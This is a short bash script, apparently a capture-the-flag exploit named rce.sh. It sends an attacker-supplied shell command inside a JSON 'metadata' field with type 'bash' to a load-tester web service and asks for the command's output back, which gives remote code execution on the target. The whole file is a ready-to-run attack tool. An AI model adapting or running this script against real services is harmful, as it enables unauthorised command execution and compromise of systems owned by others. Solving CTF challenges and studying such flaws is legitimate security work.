#!/usr/bin/env bash
# usage: ./rce.sh 'command'
T=https://loadtester-e577f10f3f9a4da68d62.kit.sasc.tf
CMD="$1"
python3 - "$CMD" <<'PY' > /tmp/body.json
import json,sys
print(json.dumps({"name":"a","namespace":"b","metadata":{"type":"bash","cmd":sys.argv[1],"returnCmdOutput":"true"}}))
PY
curl -sS -k -m 60 -X POST "$T/" -H 'Content-Type: application/json' --data-binary @/tmp/body.json
